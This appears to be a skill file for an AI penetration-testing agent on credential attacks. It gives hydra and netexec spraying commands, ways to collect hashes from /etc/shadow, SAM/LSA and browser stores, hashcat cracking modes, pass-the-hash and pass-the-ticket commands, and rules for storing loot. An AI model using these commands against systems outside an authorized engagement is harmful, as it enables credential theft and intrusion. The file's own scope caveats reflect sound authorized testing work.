---
name: credential-attacks
description: Credential acquisition and reuse - spraying, cracking, pass-the-hash/ticket, and storing loot safely in ARTEX.
---

# Credential Attacks

## Online attacks (noisy, lockout risk)
- Check the password policy / lockout threshold first.
- `hydra -L users -p 'Spring2026!' ssh://host`, `netexec smb host -u users -p pass`.
- Spray one password across users, slowly; never spray more attempts than the
  lockout window allows.
- Default creds from product docs are always worth one attempt.

## Offline attacks
- Collect hashes: `/etc/shadow`, SAM/LSA (`secretsdump`), Kerberos tickets,
  browser stores, config files, git history.
- Identify the hash type: `hashid`, `hashcat --example-hashes`.
- Crack: `hashcat -m 1000 hashes.txt rockyou.txt` (NTLM), `-m 13100`
  (kerberoast), `-m 18200` (AS-REP), `-m 1800` (sha512crypt).
- Rules and masks beat a bigger wordlist: `-r best64.rule`, `-a 3 ?u?l?l?l?d?d`.

## Reuse
- Pass-the-hash: `netexec smb host -u admin -H <ntlm>` (authorized only).
- Overpass-the-hash / pass-the-ticket: `getTGT.py`, `export KRB5CCNAME=...`.
- Test the same credential across hosts and services, in scope only.

## Loot handling
- Store every credential in ARTEX (`insert_assets` on the service with the
  `auth` field, or a `record_fact` with the source and access level).
- Never print full secrets into the final report; reference the loot id.
- Credentials stay inside the engagement: no reuse after the window closes.
